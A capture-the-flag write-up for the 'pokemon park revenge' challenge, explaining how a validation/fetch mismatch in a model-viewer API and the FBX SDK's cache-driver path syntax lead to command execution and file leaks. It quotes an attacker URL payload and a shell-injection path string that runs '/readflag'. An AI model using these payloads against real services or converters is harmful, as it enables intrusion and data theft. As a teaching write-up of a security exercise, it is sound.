# pokemon park revenge — Misc (233 pts)

**Flag:** `SEKAI{l0wk1rk3nu1n3ly_f0rg07_t0_m4k3_i7_4_r34d_0nly_f1l3sys73m_my_b4d_ch47}`

## Challenge

> fr this time

The attachment is a password-protected ZIP. The prompt says to use the original `pokemon park` flag as the
password. After decryption, the handout is the same Bun/TypeScript model viewer as the first challenge:
`/api/model` fetches a requested model, accepts GLB input directly, and converts FBX input to GLB through the
packaged `fbx2gltf` wrapper and native `FBX2glTF` binary. The Docker image has `/readflag`, executable by the app
user but not readable.

The live instance used for the solve was:

```text
https://pokemon-park2-044723cab68b.instancer.sekai.team
```

## Recon

Stock ZIP tools were a false blocker for this archive. The local WinZip-AES helper `zipaes.py` verified the
original challenge flag as the password and extracted the handout.

The decrypted revenge handout is byte-identical to the original `pokemon park` app, source, packages, and model
checksums, except `docker-compose.yml` adds:

```yaml
read_only: true
tmpfs:
  - /tmp
```

That change keeps the old exploit shape viable only if it writes under `/tmp`.

The useful web bug is still `/api/model`'s validation/fetch split. The backend validates the suffix after the last
`file://`, but `fetch()` reads the full user-controlled URL. A URL like:

```text
https://attacker/payload.fbx#file:///app/models/pm0001_00.glb
```

validates as a model path while feeding attacker-controlled FBX bytes into `FBX2glTF`.

The known external-texture primitive also still works. By converting a modified FBX whose texture path points at an
absolute readable file, `FBX2glTF` embeds that file as a GLB image bufferView. Live controls leaked
`/app/src/utils.ts` and `/app/node_modules/fbx2gltf/index.js`. Directly targeting `/readflag` did not work because
the file is execute-only.

## Vulnerability / key insight

The execution primitive comes from the Autodesk FBX SDK Maya cache reader.

An FBX can define a `Cache` object and connect it to a `Deformer` whose class string is `VertexCacheDeformer`.
With `CacheFileType=2`, the SDK reads a Maya cache XML descriptor, then opens the associated cache data file.
The SDK file layer supports an `@driver:argument` path syntax. If the cache data path is shaped as:

```text
/tmp/@/bin/sh:;${PWD%app}readflag>${PWD%app}tmp${PWD%app}pkmnflag_<nonce>;#
```

the embedded file extraction succeeds under writable `/tmp/@/...`, while the driver parser resolves `/bin/sh` as
the opener and passes the suffix through the shell. `${PWD%app}` expands from `/app` to `/`, avoiding literal slash
characters in the shell payload after the driver prefix. The command writes `/readflag` output to
`/tmp/pkmnflag_<nonce>`.

The revenge `read_only: true` setting does not stop this because both the cache-driver path and the later exfil file
live under the writable `/tmp` tmpfs.

## Exploitation

The final exploit is two requests.

1. Generate a cache-driver FBX from `pm0343_00.fbx`. It injects a top-level `Embedding` block containing the Maya
   cache XML and data file, adds the `Cache` object with `CacheFileType=2`, and connects it to a
   `VertexCacheDeformer`. Triggering it through `/api/model` executes `/readflag > /tmp/pkmnflag_<nonce>`.

2. Generate a second FBX that removes embedded `Video` objects and retargets the external texture filename to
   `/tmp/pkmnflag_<nonce>`. Triggering this through `/api/model` returns a GLB whose bytes contain the flag.

The curated live driver is:

```sh
python3 writeup/submission/solve/solve_live.py https://pokemon-park2-044723cab68b.instancer.sekai.team
```

It creates a fresh nonce, builds the cache payload, uploads it, triggers it, builds the texture-leak payload for the
same nonce file, uploads it, triggers it, and prints the first `SEKAI{...}` found in the returned GLB.

Live self-verification used two fresh temp files:

```text
/tmp/pkmnflag_32379c8e
/tmp/pkmnflag_7ad7454c
```

Both runs recovered the same flag:

```text
SEKAI{l0wk1rk3nu1n3ly_f0rg07_t0_m4k3_i7_4_r34d_0nly_f1l3sys73m_my_b4d_ch47}
```

Submitting through `toolkit/platform-adapter` returned `VERDICT: ALREADY (badAlreadySolvedChallenge)`, which is
accepted for the team under this event's auto-submission workflow.

## Flag + lesson

`SEKAI{l0wk1rk3nu1n3ly_f0rg07_t0_m4k3_i7_4_r34d_0nly_f1l3sys73m_my_b4d_ch47}`

The patch made the filesystem read-only but left `/tmp` writable, so the original FBX SDK cache-driver execution
route survived. The reusable lesson is to audit native format converters for file-driver and embedded-resource
features: they can act like miniature execution environments even when the web wrapper itself uses fixed arguments
and no shell.
